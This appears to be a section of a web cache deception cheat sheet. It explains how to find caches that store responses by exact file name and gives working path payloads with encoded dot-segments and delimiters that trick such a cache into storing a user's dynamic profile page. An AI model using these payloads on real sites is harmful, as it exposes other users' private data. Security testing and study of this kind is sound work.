# 07 — File Name Cache Rules

## Overview

Some files are near-universally present on web servers and rarely change. Caches often have explicit rules to cache these by **exact file name**.

Common targeted file names:
```
robots.txt
favicon.ico
index.html
sitemap.xml
crossdomain.xml
security.txt
humans.txt
ads.txt
apple-touch-icon.png
manifest.json
```

---

## Identifying File Name Cache Rules

Send a GET request for common file names and check if the response is cached:
```
GET /robots.txt HTTP/1.1
GET /favicon.ico HTTP/1.1
GET /sitemap.xml HTTP/1.1
```

Look for `X-Cache: hit` on the second request.

---

## Exploiting via Normalization

Only works when the **cache resolves encoded dot-segments** but the **origin doesn't**.

**Payload structure:**
```
/<dynamic-path>%2f%2e%2e%2f<filename>
```

**Example:**
```
/profile%2f%2e%2e%2frobots.txt
```

| Parser | Sees |
|---|---|
| **Cache** | Resolves `%2f%2e%2e%2f` → `/robots.txt` → matches filename rule → stores response |
| **Origin** | Doesn't normalize → sees literal path → likely returns error |

To make it work, add a **delimiter** the origin recognizes:
```
/profile;%2f%2e%2e%2frobots.txt
```

| Parser | Sees |
|---|---|
| **Cache** | Resolves to `/robots.txt` → cached ✅ |
| **Origin** | `;` truncates → `/profile` → returns profile data ✅ |

---

## Testing Cache Normalization for File Names

```
GET /profile%2f%2e%2e%2frobots.txt HTTP/1.1
```

- Response is **cached** → cache normalizes to `/robots.txt` ✅ (exploitable)
- Response is **not cached** → cache doesn't normalize

---

## Notes

- Opposite normalization (origin resolves, cache doesn't) doesn't work here — the response would only be cached if the exact filename matches
- Combine with delimiter fuzzing from `payloads/delimiter-list.txt`
- Encode **all** characters in traversal sequence when targeting cache normalization
